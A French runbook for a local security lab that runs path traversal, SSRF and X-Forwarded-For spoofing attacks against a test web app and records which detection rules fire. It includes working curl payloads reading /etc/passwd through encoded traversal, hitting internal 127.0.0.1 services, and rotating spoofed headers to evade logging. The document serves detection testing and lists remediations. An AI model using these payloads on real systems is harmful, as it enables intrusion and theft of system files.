# Runbook -- Reconnaissance, path traversal, SSRF et évasion (bonus)

- Attack Plan : `attacks/attack-plan-04-recon-ssrf.md`
- Script : `attacks/scenario-04-recon-ssrf.sh`
- Dernière exécution : 2026-10-29, pile locale

## Pré-requis

- Pile démarrée. Variable facultative : `ATTACKER_IP` (défaut 203.0.113.40).

## Commandes

```bash
./attacks/scenario-04-recon-ssrf.sh

# Exemples manuels :
curl -s -b user.txt 'http://localhost:3000/kb/view?doc=..%2f..%2fetc%2fpasswd'
curl -s -b admin.txt --data-urlencode 'url=http://127.0.0.1:9090/metrics' \
  http://localhost:3000/admin/fetch
for n in 1 2 3 4 5 6; do
  curl -s -b user.txt -o /dev/null -H "X-Forwarded-For: 203.0.113.10$n" \
    http://localhost:3000/dashboard
done
```

## Observations et alertes

| étape | vecteur | rule.id | level | MITRE | observé |
|---|---|---|---|---|---|
| A | path traversal `/kb/view` (encodé) | 100400 | 10 | T1190 | alerte en ~1 s |
| B | SSRF `/admin/fetch` vers 127.0.0.1 / localhost / 169.254 | 100410 | 12 | T1190 | alerte <1 s |
| C | rotation X-Forwarded-For (6 IP, même remote_addr) | 100520 | 8 | -- | alerte en ~1 s |

Confirmations (extraits réels) :

```
rule.id=100400 level=10 description: path traversal sur /kb/view (doc=%2e%2e%2f%2e%2e%2fapp.js) depuis 203.0.113.40
rule.id=100410 level=12 description: SSRF, /admin/fetch cible une adresse interne depuis 203.0.113.40
rule.id=100520 level=8  description: rotation de X-Forwarded-For, 5 source_ip différentes pour ::ffff:172.18.0.1 en 60 s
```

**Dwell time total du scénario** : ~14 s (les trois phases enchaînées).

## Points d'attention

- 100410 est le niveau le plus élevé du jeu de règles (12) : un SSRF interne est
  considéré comme exploitation confirmée.
- La rotation de `X-Forwarded-For` (100520) illustre que `source_ip` est
  falsifiable : la corrélation s'appuie sur `remote_addr` (non falsifiable) pour
  détecter l'évasion. C'est le pivot du bonus « passer sous le radar ».
- `/admin/fetch` exige un compte admin : un `user` reçoit un 403 →
  `access_denied` → famille 100315/100320.

## Remédiation (pour mémoire)

Path traversal : normaliser et confiner le chemin (`path.resolve` + vérification
de préfixe). SSRF : liste blanche d'hôtes, blocage des adresses privées et
link-local. Évasion : ne pas faire confiance à `X-Forwarded-For` pour une
décision de sécurité.
